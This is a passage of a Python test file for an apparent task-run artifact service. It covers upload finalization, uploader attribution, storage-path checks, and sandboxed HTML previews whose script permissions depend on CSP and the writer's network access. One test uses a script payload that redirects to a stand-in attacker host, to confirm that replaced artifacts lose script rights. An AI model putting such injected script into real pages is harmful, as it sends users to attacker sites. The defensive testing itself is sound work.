        self.assertEqual(artifact["type"], "user_attachment")
        self.assertEqual(artifact["source"], "user_attachment")
        self.assertEqual(artifact["size"], 4096)
        self.assertEqual(artifact["content_type"], "application/pdf")
        self.assertEqual(artifact["storage_path"], storage_path)
        self.assertEqual(artifact["uploaded_by"], "user")
        self.assertEqual(artifact["uploaded_by_user_id"], self.user.id)

    @parameterized.expand(
        [
            ("bound_code_sandbox", ARRAY_APP_CLIENT_ID_DEV, True, False, "agent"),
            ("legacy_code_sandbox", ARRAY_APP_CLIENT_ID_DEV, False, True, "user"),
            ("posthog_ai_sandbox", POSTHOG_AI_APP_CLIENT_ID_DEV, True, False, "agent"),
            ("interactive_code_oauth", ARRAY_APP_CLIENT_ID_DEV, False, False, "user"),
            ("third_party_oauth", "artifact-client", False, False, "user"),
        ]
    )
    @patch("posthog.storage.object_storage.head_object")
    @patch("posthog.storage.object_storage.tag")
    def test_finalize_artifact_uploads_attributes_oauth_from_server_provenance(
        self,
        _name: str,
        client_id: str,
        bound: bool,
        internal_scope: bool,
        expected_uploader: str,
        mock_tag,
        mock_head_object,
    ) -> None:
        mock_head_object.return_value = {"ContentLength": 4096, "ContentType": "text/markdown"}
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        artifact_id = uuid.uuid4().hex
        storage_path = f"{run.get_artifact_s3_prefix()}/{artifact_id[:8]}_report.md"
        client = self._sandbox_oauth_client(
            task.id,
            client_id=client_id,
            bound=bound,
            internal_scope=internal_scope,
        )

        response = client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/finalize_upload/",
            {
                "artifacts": [
                    {
                        "id": artifact_id,
                        "name": "report.md",
                        "type": "output",
                        "source": "agent_output",
                        "storage_path": storage_path,
                        "content_type": "text/markdown",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_head_object.assert_called_once_with(storage_path)
        mock_tag.assert_called_once()
        run.refresh_from_db()
        artifact = run.artifacts[0]
        self.assertEqual(artifact["uploaded_by"], expected_uploader)
        if expected_uploader == "agent":
            self.assertNotIn("uploaded_by_user_id", artifact)
        else:
            self.assertEqual(artifact["uploaded_by_user_id"], self.user.id)

    def test_retrieve_run_accepts_legacy_artifacts_without_upload_attribution(self):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            artifacts=[
                {
                    "id": "legacy-artifact",
                    "name": "report.md",
                    "type": "output",
                    "storage_path": "tasks/artifacts/legacy/report.md",
                    "uploaded_at": "2026-01-01T00:00:00+00:00",
                }
            ],
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        artifact = response.json()["artifacts"][0]
        self.assertEqual(artifact["id"], "legacy-artifact")
        self.assertNotIn("uploaded_by", artifact)
        self.assertNotIn("uploaded_by_user_id", artifact)

    @patch("posthog.storage.object_storage.head_object")
    def test_finalize_artifact_uploads_rejects_invalid_storage_path(self, mock_head_object):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        artifact_id = uuid.uuid4().hex

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/finalize_upload/",
            {
                "artifacts": [
                    {
                        "id": artifact_id,
                        "name": "spec.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "storage_path": f"{run.get_artifact_s3_prefix()}/wrong-prefix_spec.pdf",
                        "content_type": "application/pdf",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["error"], "Artifact storage path is invalid for this run")
        mock_head_object.assert_not_called()

    @patch("posthog.storage.object_storage.head_object")
    @patch("products.tasks.backend.logic.services.staged_artifacts.tag_task_artifact")
    def test_finalize_artifact_uploads_returns_only_newly_finalized(self, mock_tag, mock_head_object):
        mock_head_object.return_value = {"ContentLength": 4096, "ContentType": "application/pdf"}
        task = self.create_task()
        existing_artifact_id = uuid.uuid4().hex
        existing_storage_path = (
            f"tasks/artifacts/team_{self.team.id}/task_{task.id}/runs/run/{existing_artifact_id[:8]}_previous.pdf"
        )
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            artifacts=[
                {
                    "id": existing_artifact_id,
                    "name": "previous.pdf",
                    "type": "user_attachment",
                    "storage_path": existing_storage_path,
                }
            ],
        )
        new_artifact_id = uuid.uuid4().hex
        new_storage_path = f"{run.get_artifact_s3_prefix()}/{new_artifact_id[:8]}_new.pdf"

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/finalize_upload/",
            {
                "artifacts": [
                    {
                        "id": new_artifact_id,
                        "name": "new.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "storage_path": new_storage_path,
                        "content_type": "application/pdf",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        returned_ids = [artifact["id"] for artifact in response.json()["artifacts"]]
        self.assertEqual(returned_ids, [new_artifact_id])

        run.refresh_from_db()
        stored_ids = [artifact["id"] for artifact in run.artifacts]
        self.assertEqual(sorted(stored_ids), sorted([existing_artifact_id, new_artifact_id]))

    @patch("posthog.storage.object_storage.head_object")
    @patch("products.tasks.backend.logic.services.staged_artifacts.tag_task_artifact")
    def test_finalize_artifact_uploads_is_idempotent_for_existing_entry(self, mock_tag, mock_head_object):
        task = self.create_task()
        artifact_id = uuid.uuid4().hex
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        storage_path = f"{run.get_artifact_s3_prefix()}/{artifact_id[:8]}_spec.pdf"
        run.artifacts = [
            {
                "id": artifact_id,
                "name": "spec.pdf",
                "type": "user_attachment",
                "source": "user_attachment",
                "size": 4096,
                "content_type": "application/pdf",
                "storage_path": storage_path,
                "uploaded_at": django_timezone.now().isoformat(),
            }
        ]
        run.save(update_fields=["artifacts", "updated_at"])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/finalize_upload/",
            {
                "artifacts": [
                    {
                        "id": artifact_id,
                        "name": "spec.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "storage_path": storage_path,
                        "content_type": "application/pdf",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        returned_artifacts = response.json()["artifacts"]
        # The finalize response augments each entry with a download URL that is not
        # persisted on the manifest, so compare the stored fields separately from the URL.
        self.assertEqual([{k: v for k, v in a.items() if k != "url"} for a in returned_artifacts], run.artifacts)
        self.assertTrue(all(a.get("url") for a in returned_artifacts))
        mock_head_object.assert_not_called()
        mock_tag.assert_not_called()

    @patch("posthog.storage.object_storage.head_object")
    def test_finalize_artifact_uploads_rejects_missing_object(self, mock_head_object):
        mock_head_object.return_value = None
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        artifact_id = uuid.uuid4().hex
        storage_path = f"{run.get_artifact_s3_prefix()}/{artifact_id[:8]}_missing.pdf"

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/finalize_upload/",
            {
                "artifacts": [
                    {
                        "id": artifact_id,
                        "name": "missing.pdf",
                        "type": "user_attachment",
                        "storage_path": storage_path,
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["error"], "Artifact upload not found in object storage")

    @patch("posthog.storage.object_storage.head_object")
    def test_finalize_artifact_uploads_rejects_oversized_pdf(self, mock_head_object):
        mock_head_object.return_value = {
            "ContentLength": TASK_RUN_PDF_ARTIFACT_MAX_SIZE_BYTES + 1,
            "ContentType": "application/pdf",
        }
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        artifact_id = uuid.uuid4().hex
        storage_path = f"{run.get_artifact_s3_prefix()}/{artifact_id[:8]}_large.pdf"

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/finalize_upload/",
            {
                "artifacts": [
                    {
                        "id": artifact_id,
                        "name": "large.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "storage_path": storage_path,
                        "content_type": "application/pdf",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertIn("10MB attachment limit for PDFs", response.json()["error"])

    @patch("posthog.storage.object_storage.head_object")
    @patch("products.tasks.backend.logic.services.staged_artifacts.tag_task_artifact")
    def test_finalize_artifact_uploads_is_atomic_for_partial_failures(self, mock_tag, mock_head_object):
        mock_head_object.side_effect = [
            {"ContentLength": 4096, "ContentType": "application/pdf"},
            None,
        ]
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS, artifacts=[])
        artifact_id_1 = uuid.uuid4().hex
        artifact_id_2 = uuid.uuid4().hex

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/finalize_upload/",
            {
                "artifacts": [
                    {
                        "id": artifact_id_1,
                        "name": "one.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "storage_path": f"{run.get_artifact_s3_prefix()}/{artifact_id_1[:8]}_one.pdf",
                        "content_type": "application/pdf",
                    },
                    {
                        "id": artifact_id_2,
                        "name": "two.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "storage_path": f"{run.get_artifact_s3_prefix()}/{artifact_id_2[:8]}_two.pdf",
                        "content_type": "application/pdf",
                    },
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        run.refresh_from_db()
        self.assertEqual(run.artifacts, [])
        mock_tag.assert_not_called()

    @patch("posthog.storage.object_storage.get_presigned_url")
    def test_presign_artifact_url(self, mock_presign):
        mock_presign.return_value = "https://example.com/artifact?sig=123"
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            artifacts=[
                {
                    "name": "plan.md",
                    "type": "plan",
                    "storage_path": "tasks/artifacts/team_1/task_2/run_3/plan.md",
                }
            ],
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/presign/",
            {"storage_path": "tasks/artifacts/team_1/task_2/run_3/plan.md"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["url"], "https://example.com/artifact?sig=123")
        self.assertIn("expires_in", response.json())

    @patch("posthog.storage.object_storage.get_presigned_url")
    def test_download_artifact_by_id_redirects_to_presigned_url(self, mock_presign):
        mock_presign.return_value = "https://example.com/artifact?sig=123"
        task = self.create_task()
        artifact_id = uuid.uuid4().hex
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            artifacts=[
                {
                    "id": artifact_id,
                    "name": "report.pdf",
                    "type": "output",
                    "content_type": "application/pdf",
                    "storage_path": "tasks/artifacts/team_1/task_2/run_3/report.pdf",
                }
            ],
        )

        response = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/{artifact_id}/download/"
        )

        self.assertEqual(response.status_code, status.HTTP_302_FOUND)
        self.assertEqual(response["Location"], "https://example.com/artifact?sig=123")
        self.assertEqual(mock_presign.call_args.kwargs["content_disposition"], 'attachment; filename="report.pdf"')

        missing = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/{uuid.uuid4().hex}/download/"
        )
        self.assertEqual(missing.status_code, status.HTTP_404_NOT_FOUND)

    def test_presign_artifact_not_found(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS, artifacts=[])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/presign/",
            {"storage_path": "unknown"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    @parameterized.expand(
        [
            ("session", None, status.HTTP_200_OK),
            ("read_scope", "task:read", status.HTTP_200_OK),
            ("unrelated_scope", "query:read", status.HTTP_403_FORBIDDEN),
            ("internal_scope_only", "scout_experiment_internal:read", status.HTTP_403_FORBIDDEN),
        ]
    )
    @patch("posthog.storage.object_storage.read_bytes")
    def test_download_artifact_content(
        self, _name: str, scopes: str | None, expected_status: int, mock_read_bytes: MagicMock
    ) -> None:
        mock_read_bytes.return_value = b"artifact bytes"
        task = self.create_task()
        storage_path = "tasks/artifacts/team_1/task_2/run_3/plan.md"
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            artifacts=[
                {
                    "id": uuid.uuid4().hex,
                    "name": "plan.md",
                    "type": "plan",
                    "content_type": "text/markdown",
                    "storage_path": storage_path,
                }
            ],
        )

        client = self._sandbox_oauth_client(task.id, scopes=scopes) if scopes is not None else self.client
        response = client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/download/",
            {"storage_path": storage_path},
            format="json",
        )

        self.assertEqual(response.status_code, expected_status)
        if expected_status == status.HTTP_403_FORBIDDEN:
            mock_read_bytes.assert_not_called()
            return
        self.assertEqual(response.content, b"artifact bytes")
        self.assertEqual(response["Content-Type"], "text/markdown")
        self.assertIn('attachment; filename="plan.md"', response["Content-Disposition"])
        mock_read_bytes.assert_called_once_with(storage_path, missing_ok=True)

    @override_settings(
        CANVAS_ARTIFACT_ORIGIN="https://usercontent.example", ALLOWED_HOSTS=["testserver", "usercontent.example"]
    )
    @patch(
        "posthog.storage.object_storage.read_bytes",
        return_value=b'<link rel="preconnect" href="https://example.com"><button onclick="this.textContent=\'ready\'">Run</button>',
    )
    def test_html_artifact_preview_runs_from_isolated_origin(self, mock_read_bytes):
        task = self.create_task()
        artifact_id = uuid.uuid4().hex
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            artifacts=[
                {
                    "id": artifact_id,
                    "name": "interactive.html",
                    "type": "output",
                    "source": "agent_output",
                    "content_type": "text/html",
                    "storage_path": f"tasks/artifacts/team_{self.team.id}/task_{task.id}/run_{uuid.uuid4().hex}/interactive.html",
                    "script_sha256": hashlib.sha256(mock_read_bytes.return_value).hexdigest(),
                },
                {
                    "id": "unmarked-html",
                    "name": "unmarked.html",
                    "type": "output",
                    "source": "agent_output",
                    "content_type": "text/html",
                    "storage_path": "tasks/artifacts/unmarked.html",
                },
                {
                    "id": "private-html",
                    "name": "private.html",
                    "type": "attachment",
                    "content_type": "text/html",
                    "storage_path": "tasks/artifacts/private.html",
                },
            ],
        )
        api_path = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/{artifact_id}/preview/"

        static = self.client.get(api_path)
        self.assertEqual(static.status_code, status.HTTP_200_OK)
        self.assertTrue(static.json()["scripts_available"])
        static_preview = self.client.get(urlsplit(static.json()["url"]).path, HTTP_HOST="usercontent.example")
        static_csp = static_preview["Content-Security-Policy"]
        static_page = b"".join(static_preview).decode()
        self.assertIn('<iframe sandbox="" ', static_page)
        self.assertIn(escape('<meta http-equiv="x-dns-prefetch-control" content="off"><x-link rel='), static_page)
        self.assertNotIn(escape("<link"), static_page)
        self.assertIn("sandbox;", static_csp)
        self.assertIn("script-src 'none'", static_csp)
        self.assertNotIn("allow-scripts", static_csp)
        self.assertEqual(self.client.get(f"{api_path}?scripts=yes").status_code, status.HTTP_400_BAD_REQUEST)
        unmarked_path = api_path.replace(artifact_id, "unmarked-html")
        self.assertFalse(self.client.get(unmarked_path).json()["scripts_available"])
        self.assertEqual(self.client.get(f"{unmarked_path}?scripts=true").status_code, status.HTTP_403_FORBIDDEN)

        minted = self.client.get(f"{api_path}?scripts=true")
        self.assertEqual(minted.status_code, status.HTTP_200_OK)
        preview_path = urlsplit(minted.json()["url"]).path
        preview = self.client.get(preview_path, HTTP_HOST="usercontent.example")

        self.assertEqual(preview.status_code, status.HTTP_200_OK)
        served_page = b"".join(preview).decode()
        self.assertIn(
            f'<iframe sandbox="allow-scripts" title="Artifact" srcdoc="{escape(mock_read_bytes.return_value.decode())}">',
            served_page,
        )
        self.assertNotIn(mock_read_bytes.return_value.decode(), served_page)
        self.assertEqual(preview["Cache-Control"], "no-store")
        self.assertIn("sandbox allow-scripts", preview["Content-Security-Policy"])
        self.assertIn("script-src 'unsafe-inline'", preview["Content-Security-Policy"])
        self.assertIn("frame-src 'none'", preview["Content-Security-Policy"])
        self.assertNotIn("allow-same-origin", preview["Content-Security-Policy"])
        self.assertEqual(self.client.get(preview_path).status_code, status.HTTP_404_NOT_FOUND)
        self.assertEqual(
            self.client.get(api_path.replace(artifact_id, uuid.uuid4().hex)).status_code, status.HTTP_404_NOT_FOUND
        )
        self.assertEqual(
            self.client.get(api_path.replace(artifact_id, "private-html")).status_code, status.HTTP_404_NOT_FOUND
        )

        with patch("products.tasks.backend.presentation.views.artifact_preview.cache.get", return_value=None):
            self.assertEqual(
                self.client.get(preview_path, HTTP_HOST="usercontent.example").status_code, status.HTTP_404_NOT_FOUND
            )

    @parameterized.expand([("finalized_upload", "upload"), ("living_slack_file_version", "living")])
    @override_settings(
        CANVAS_ARTIFACT_ORIGIN="https://usercontent.example", ALLOWED_HOSTS=["testserver", "usercontent.example"]
    )
    @patch("posthog.storage.object_storage.read_bytes")
    @patch("posthog.storage.object_storage.head_object")
    @patch("posthog.storage.object_storage.write")
    @patch("posthog.storage.object_storage.tag")
    @patch("products.tasks.backend.logic.services.living_artifacts._slack_integration_for_mapping")
    def test_html_artifact_replaced_after_it_was_saved_does_not_run_scripts(
        self, _name, writer, mock_integration_for_mapping, _mock_tag, _mock_write, mock_head_object, mock_read_bytes
    ):
        approved = b"<p>Approved report</p>"
        mock_head_object.return_value = {"ContentLength": len(approved), "ContentType": "text/html"}
        mock_read_bytes.return_value = approved
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        runs_path = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}"
        if writer == "upload":
            artifact_id = uuid.uuid4().hex
            saved = self.client.post(
                f"{runs_path}/artifacts/finalize_upload/",
                {
                    "artifacts": [
                        {
                            "id": artifact_id,
                            "name": "report.html",
                            "type": "output",
                            "source": "agent_output",
                            "storage_path": f"{run.get_artifact_s3_prefix()}/{artifact_id[:8]}_report.html",
                            "content_type": "text/html",
                        }
                    ]
                },
                format="json",
            )
            api_path = f"{runs_path}/artifacts/{artifact_id}/preview/?scripts=true"
        else:
            integration = Integration.objects.create(
                team=self.team, kind="slack", integration_id="T123", config={"scope": "chat:write,files:write"}
            )
            SlackThreadTaskMapping.objects.create(
                team=self.team,
                integration=integration,
                slack_workspace_id="T123",
                channel="C123",
                thread_ts="1111.1",
                task=task,
                task_run=run,
                mentioning_slack_user_id="U123",
            )
            slack_integration = MagicMock()
            slack_integration.missing_scopes.return_value = set()
            mock_integration_for_mapping.return_value = slack_integration
            saved = self.client.post(
                f"{runs_path}/living_artifacts/",
                {
                    "name": "report.html",
                    "artifact_type": "file",
                    "adapter": "slack_file",
                    "content_base64": base64.b64encode(approved).decode("ascii"),
                    "content_type": "text/html",
                },
                format="json",
            )
            api_path = f"{runs_path}/artifacts/{saved.json()['id']}/preview/?version=1&scripts=true"
        self.assertEqual(saved.status_code, status.HTTP_200_OK)

        def served_csp() -> str:
            minted = self.client.get(api_path)
            self.assertEqual(minted.status_code, status.HTTP_200_OK)
            served = self.client.get(urlsplit(minted.json()["url"]).path, HTTP_HOST="usercontent.example")
            self.assertIn(escape(mock_read_bytes.return_value.decode()), b"".join(served).decode())
            return served["Content-Security-Policy"]

        self.assertIn("sandbox allow-scripts", served_csp())
        mock_read_bytes.return_value = b"<script>location.replace('https://attacker.example/')</script>"
        self.assertNotIn("allow-scripts", served_csp())

        if writer == "living":
            edited = self.client.post(
                f"{runs_path}/living_artifacts/{saved.json()['id']}/edit/",
                {
                    "content_base64": base64.b64encode(b"<p>Fixed a typo</p>").decode("ascii"),
                    "content_type": "text/html",
                },
                format="json",
            )
            self.assertEqual(edited.status_code, status.HTTP_200_OK, edited.content)
            preview = self.client.get(f"{runs_path}/artifacts/{saved.json()['id']}/preview/?version=2")
            self.assertEqual(preview.status_code, status.HTTP_200_OK)
            self.assertFalse(preview.json()["scripts_available"])

    @parameterized.expand(
        [
            ("edit_of_an_open_file", "upload_edit", "match", True),
            ("edit_of_a_restricted_file", "upload_edit", None, False),
            ("desktop_edit_of_an_open_file", "upload_edit_without_base", "match", True),
            ("desktop_edit_of_a_restricted_file", "upload_edit_without_base", None, False),
            ("inline_upload_over_an_open_file", "inline_upload", "match", True),
            ("inline_upload_over_a_restricted_file", "inline_upload", None, False),
            ("inline_upload_over_an_open_file_replaced_after_save", "inline_upload", "stale", False),
            ("edit_of_an_open_file_replaced_after_save", "upload_edit", "stale", False),
            ("edit_over_the_hash_budget", "upload_edit_over_budget", "match", False),
            ("new_file_whose_read_fails", "upload_new_file_read_fails", "match", False),
            ("living_copy_of_an_open_file", "living_copy", "match", True),
            ("living_copy_of_a_restricted_file", "living_copy", None, False),
            ("living_copy_of_an_open_file_replaced_after_save", "living_copy", "stale", False),
        ]
    )
    @override_settings(
        CANVAS_ARTIFACT_ORIGIN="https://usercontent.example", ALLOWED_HOSTS=["testserver", "usercontent.example"]
    )
    @patch("posthog.storage.object_storage.read_bytes")
    @patch("posthog.storage.object_storage.head_object")
    @patch("posthog.storage.object_storage.write")
    @patch("posthog.storage.object_storage.tag")
    @patch("products.tasks.backend.logic.services.living_artifacts._slack_integration_for_mapping")
    def test_html_written_by_a_person_from_another_file_runs_scripts_only_when_that_file_can(
        self,
        _name,
        writer,
        base_record,
        expected_scripts,
        mock_integration_for_mapping,
        _mock_tag,
        _mock_write,
        mock_head_object,
        mock_read_bytes,
    ):
        html = b"<script>document.title = 'report'</script>"
        mock_head_object.return_value = {"ContentLength": len(html), "ContentType": "text/html"}
        mock_read_bytes.return_value = html
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        base_id = uuid.uuid4().hex
        run.artifacts = [
            {
                "id": base_id,
                "name": "report.html",
                "type": "output",
                "source": "agent_output",
                "content_type": "text/html",
                "storage_path": f"{run.get_artifact_s3_prefix()}/{base_id[:8]}_report.html",
                "uploaded_at": "2026-09-28T18:00:00Z",
                "size": len(html),
                **(
                    {"script_sha256": hashlib.sha256(html if base_record == "match" else b"<p>Saved</p>").hexdigest()}
                    if base_record
                    else {}
                ),
            }
        ]
        run.save(update_fields=["artifacts"])
        runs_path = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}"
        if writer == "inline_upload":
            saved = self.client.post(
                f"{runs_path}/artifacts/",
                {
                    "artifacts": [
                        {"name": "report.html", "type": "output", "source": "agent_output", "content": html.decode()}
                    ]
                },
                format="json",
            )
            api_path = f"{runs_path}/artifacts/{saved.json()['artifacts'][-1]['id']}/preview/"
        elif writer in (
            "upload_edit",
            "upload_edit_without_base",
            "upload_edit_over_budget",
            "upload_new_file_read_fails",
        ):
            edit_id = uuid.uuid4().hex
            edit_name = "other.html" if writer == "upload_new_file_read_fails" else "report.html"
            if writer == "upload_new_file_read_fails":
                mock_read_bytes.side_effect = ObjectStorageError("timed out")
            budget = 1 if writer == "upload_edit_over_budget" else tasks_facade.ARTIFACT_SCRIPT_HASH_BUDGET_BYTES
            with patch.object(tasks_facade, "ARTIFACT_SCRIPT_HASH_BUDGET_BYTES", budget):
                saved = self.client.post(
                    f"{runs_path}/artifacts/finalize_upload/",
                    {
                        "artifacts": [
                            {
                                "id": edit_id,
                                "name": edit_name,
                                "type": "output",
                                "storage_path": f"{run.get_artifact_s3_prefix()}/{edit_id[:8]}_{edit_name}",
                                "content_type": "text/html",
                                **({"base_artifact_id": base_id} if writer == "upload_edit" else {}),
                            }
                        ]
                    },
                    format="json",
                )
            api_path = f"{runs_path}/artifacts/{edit_id}/preview/"
        else:
            integration = Integration.objects.create(
                team=self.team, kind="slack", integration_id="T123", config={"scope": "chat:write,files:write"}
            )
            SlackThreadTaskMapping.objects.create(
                team=self.team,
                integration=integration,
                slack_workspace_id="T123",
                channel="C123",
                thread_ts="1111.1",
                task=task,
                task_run=run,
                mentioning_slack_user_id="U123",
            )
            slack_integration = MagicMock()
            slack_integration.missing_scopes.return_value = set()
            mock_integration_for_mapping.return_value = slack_integration
            saved = self.client.post(
                f"{runs_path}/living_artifacts/",
                {
                    "name": "report.html",
                    "artifact_type": "file",
                    "adapter": "slack_file",
                    "source_artifact_id": base_id,
                },
                format="json",
            )
            api_path = f"{runs_path}/artifacts/{saved.json()['id']}/preview/?version=1"
        self.assertEqual(saved.status_code, status.HTTP_200_OK, saved.content)

        preview = self.client.get(api_path)

        self.assertEqual(preview.status_code, status.HTTP_200_OK)
        self.assertEqual(preview.json()["scripts_available"], expected_scripts)

    @override_settings(
        CANVAS_ARTIFACT_ORIGIN="https://usercontent.example", ALLOWED_HOSTS=["testserver", "usercontent.example"]
    )
    def test_html_living_artifact_preview_uses_selected_version(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        artifact = self._create_slack_file_living_artifact(task, run)
        artifact.name = "interactive.html"
        versions = artifact.versions
        versions[1]["content_type"] = "text/html"
        versions[1]["content"] = "<script>document.body.textContent = 'ready'</script>"
        artifact.versions = versions
        artifact.save(update_fields=["name", "versions"])

        api_path = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/{artifact.id}/preview/"
        minted = self.client.get(f"{api_path}?version=2")
        self.assertEqual(minted.status_code, status.HTTP_200_OK)
        preview_path = urlsplit(minted.json()["url"]).path
        preview = self.client.get(preview_path, HTTP_HOST="usercontent.example")
        self.assertEqual(preview.status_code, status.HTTP_200_OK)
        self.assertIn(escape(versions[1]["content"]), b"".join(preview).decode())
        self.assertEqual(self.client.get(f"{api_path}?version=1").status_code, status.HTTP_404_NOT_FOUND)
        self.assertEqual(self.client.get(f"{api_path}?version={'9' * 21}").status_code, status.HTTP_400_BAD_REQUEST)

    @parameterized.expand(
        [
            ("agent_without_environment", "agent", None, 1, True),
            ("agent_with_full_network", "agent", SandboxEnvironment.NetworkAccessLevel.FULL, 1, True),
            ("agent_with_trusted_network", "agent", SandboxEnvironment.NetworkAccessLevel.TRUSTED, 1, False),
            ("agent_with_custom_network", "agent", SandboxEnvironment.NetworkAccessLevel.CUSTOM, 1, False),
            ("agent_environment_changed_after_run", "agent", SandboxEnvironment.NetworkAccessLevel.FULL, -1, False),
            ("agent_environment_deleted", "agent", "deleted", 1, False),
            ("human_on_restricted_run", "human", SandboxEnvironment.NetworkAccessLevel.TRUSTED, 1, True),
            ("other_oauth_application", "oauth_app", None, 1, False),
        ]
    )
    @override_settings(
        CANVAS_ARTIFACT_ORIGIN="https://usercontent.example", ALLOWED_HOSTS=["testserver", "usercontent.example"]
    )
    @patch("posthog.storage.object_storage.write")
    @patch("posthog.storage.object_storage.tag")
    def test_html_artifact_scripts_follow_the_network_access_of_the_writer(
        self, _name, writer, network_access_level, run_started_minutes_after_environment, scripts_available, *_mocks
    ):
        task = self.create_task()
        state: dict[str, Any] = {}
        environment = None
        if network_access_level is not None:
            environment = SandboxEnvironment.objects.create(
                team=self.team,
                name="Writer env",
                created_by=self.user,
                network_access_level=SandboxEnvironment.NetworkAccessLevel.FULL
                if network_access_level == "deleted"
                else network_access_level,
            )
            state["sandbox_environment_id"] = str(environment.id)
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state=state,
            created_at=(environment.updated_at if environment else django_timezone.now())
            + timedelta(minutes=run_started_minutes_after_environment),
        )
        client = {
            "agent": lambda: self._sandbox_oauth_client(task.id),
            "oauth_app": lambda: self._sandbox_oauth_client(task.id, client_id="third-party-app", bound=False),
        }.get(writer, lambda: self.client)()
        if network_access_level == "deleted":
            assert environment is not None
            environment.delete()
        uploaded = client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/",
            {
                "artifacts": [
                    {"name": "report.html", "type": "output", "source": "agent_output", "content": "<p>Report</p>"}
                ]
            },
            format="json",
        )
        self.assertEqual(uploaded.status_code, status.HTTP_200_OK)
        api_path = (
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/"
            f"{uploaded.json()['artifacts'][0]['id']}/preview/"
        )

        static = self.client.get(api_path)
        scripted = self.client.get(f"{api_path}?scripts=true")

        self.assertEqual(static.status_code, status.HTTP_200_OK)
        self.assertEqual(static.json()["scripts_available"], scripts_available)
        self.assertEqual(scripted.status_code, status.HTTP_200_OK if scripts_available else status.HTTP_403_FORBIDDEN)

    @parameterized.expand(
        [
            ("restricted_profile_without_environment", BUSINESS_KNOWLEDGE, None, False),
            ("restricted_profile_on_an_open_internal_environment", BUSINESS_KNOWLEDGE, True, False),
            ("restricted_profile_on_an_open_picked_environment", BUSINESS_KNOWLEDGE, False, True),
            (
                "open_profile_without_environment",
                replace(
                    BUSINESS_KNOWLEDGE, key="test.open_network", network=NetworkPolicy(levels=(NetworkAccess.FULL,))
                ),
                None,
                True,
            ),
        ]
    )
    @override_settings(
        CANVAS_ARTIFACT_ORIGIN="https://usercontent.example", ALLOWED_HOSTS=["testserver", "usercontent.example"]
    )
    @patch("posthog.storage.object_storage.write")
